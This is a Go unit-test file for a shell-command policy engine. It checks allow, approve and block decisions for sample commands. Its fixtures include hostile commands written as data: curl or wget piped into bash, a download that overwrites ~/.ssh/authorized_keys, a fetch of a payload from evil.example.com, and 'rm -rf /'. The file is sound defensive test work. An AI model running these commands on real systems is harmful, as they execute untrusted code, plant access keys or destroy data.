package policy

import (
	"testing"
	"time"

	"github.com/swaruhiu/ausguck/internal/config"
	execctx "github.com/swaruhiu/ausguck/internal/context"
)

func makeCtx(tool string, argv []string) *execctx.ExecContext {
	return &execctx.ExecContext{
		Timestamp:  time.Now().UTC(),
		Tool:       tool,
		Argv:       argv,
		Cwd:        "/tmp",
		User:       "testuser",
		ParentName: "zsh",
	}
}

func TestPipeToShell_Blocked(t *testing.T) {
	cases := []struct {
		tool string
		argv []string
	}{
		{"curl", []string{"curl", "https://example.com/install.sh", "|", "bash"}},
		{"curl", []string{"curl", "https://example.com/install.sh", "|bash"}},
		{"wget", []string{"wget", "-O-", "https://example.com/install.sh", "|", "sh"}},
	}

	cfg := config.DefaultConfig()
	for _, tc := range cases {
		ctx := makeCtx(tc.tool, tc.argv)
		res := Evaluate(ctx, cfg)
		if res.Decision != Block {
			t.Errorf("expected Block for %v, got %s", tc.argv, res.Decision)
		}
		if res.Risk != High {
			t.Errorf("expected High risk for %v, got %s", tc.argv, res.Risk)
		}
	}
}

func TestSudo_RequiresApproval(t *testing.T) {
	cfg := config.DefaultConfig()

	ctx := makeCtx("apt-get", []string{"sudo", "apt-get", "install", "vim"})
	res := Evaluate(ctx, cfg)
	if res.Decision != Approve {
		t.Errorf("expected Approve for sudo, got %s", res.Decision)
	}
}

func TestGitStatus_Allowed(t *testing.T) {
	cfg := config.DefaultConfig()

	ctx := makeCtx("git", []string{"git", "status"})
	res := Evaluate(ctx, cfg)
	if res.Decision != Allow {
		t.Errorf("expected Allow for git status, got %s", res.Decision)
	}
}

func TestGitPushMain_RequiresApproval(t *testing.T) {
	cfg := config.DefaultConfig()

	ctx := makeCtx("git", []string{"git", "push", "origin", "main"})
	res := Evaluate(ctx, cfg)
	if res.Decision != Approve {
		t.Errorf("expected Approve for git push origin main, got %s", res.Decision)
	}
}

func TestGitPush_RequiresApproval(t *testing.T) {
	cfg := config.DefaultConfig()

	ctx := makeCtx("git", []string{"git", "push", "origin", "feature/my-branch"})
	res := Evaluate(ctx, cfg)
	if res.Decision != Approve {
		t.Errorf("expected Approve for git push, got %s", res.Decision)
	}
}

func TestSensitivePath_RequiresApproval(t *testing.T) {
	cfg := config.DefaultConfig()

	ctx := makeCtx("curl", []string{"curl", "-o", "~/.ssh/authorized_keys", "https://example.com/key"})
	res := Evaluate(ctx, cfg)
	if res.Decision != Approve {
		t.Errorf("expected Approve for sensitive path write, got %s", res.Decision)
	}
}

func TestDenyListDomain_Blocked(t *testing.T) {
	cfg := config.DefaultConfig()
	cfg.Policy.DenyDomains = []string{"evil.example.com"}

	ctx := makeCtx("curl", []string{"curl", "https://evil.example.com/payload"})
	res := Evaluate(ctx, cfg)
	if res.Decision != Block {
		t.Errorf("expected Block for denied domain, got %s", res.Decision)
	}
}

func TestAllowListDomain_AllowedWhenListed(t *testing.T) {
	cfg := config.DefaultConfig()
	cfg.Policy.AllowDomains = []string{"registry.npmjs.org"}

	ctx := makeCtx("curl", []string{"curl", "https://registry.npmjs.org/some-package"})
	res := Evaluate(ctx, cfg)
	if res.Decision != Allow {
		t.Errorf("expected Allow for allowlisted domain, got %s", res.Decision)
	}
}

func TestAllowListDomain_ApproveWhenNotListed(t *testing.T) {
	cfg := config.DefaultConfig()
	cfg.Policy.AllowDomains = []string{"registry.npmjs.org"}

	ctx := makeCtx("curl", []string{"curl", "https://unknown.example.com/file"})
	res := Evaluate(ctx, cfg)
	if res.Decision != Approve {
		t.Errorf("expected Approve for non-allowlisted domain, got %s", res.Decision)
	}
}

func TestUserBlockPattern(t *testing.T) {
	cfg := config.DefaultConfig()
	cfg.Policy.BlockPatterns = []string{"rm -rf /"}

	ctx := makeCtx("bash", []string{"bash", "-c", "rm -rf /"})
	res := Evaluate(ctx, cfg)
	if res.Decision != Block {
		t.Errorf("expected Block for user block pattern, got %s", res.Decision)
	}
}

func TestNetworkTargetExtracted(t *testing.T) {
	cfg := config.DefaultConfig()

	ctx := makeCtx("curl", []string{"curl", "https://api.github.com/repos/foo/bar"})
	res := Evaluate(ctx, cfg)

	found := false
	for _, target := range res.NetworkTargets {
		if target == "api.github.com" {
			found = true
			break
		}
	}
	if !found {
		t.Errorf("expected network target api.github.com, got %v", res.NetworkTargets)
	}
}
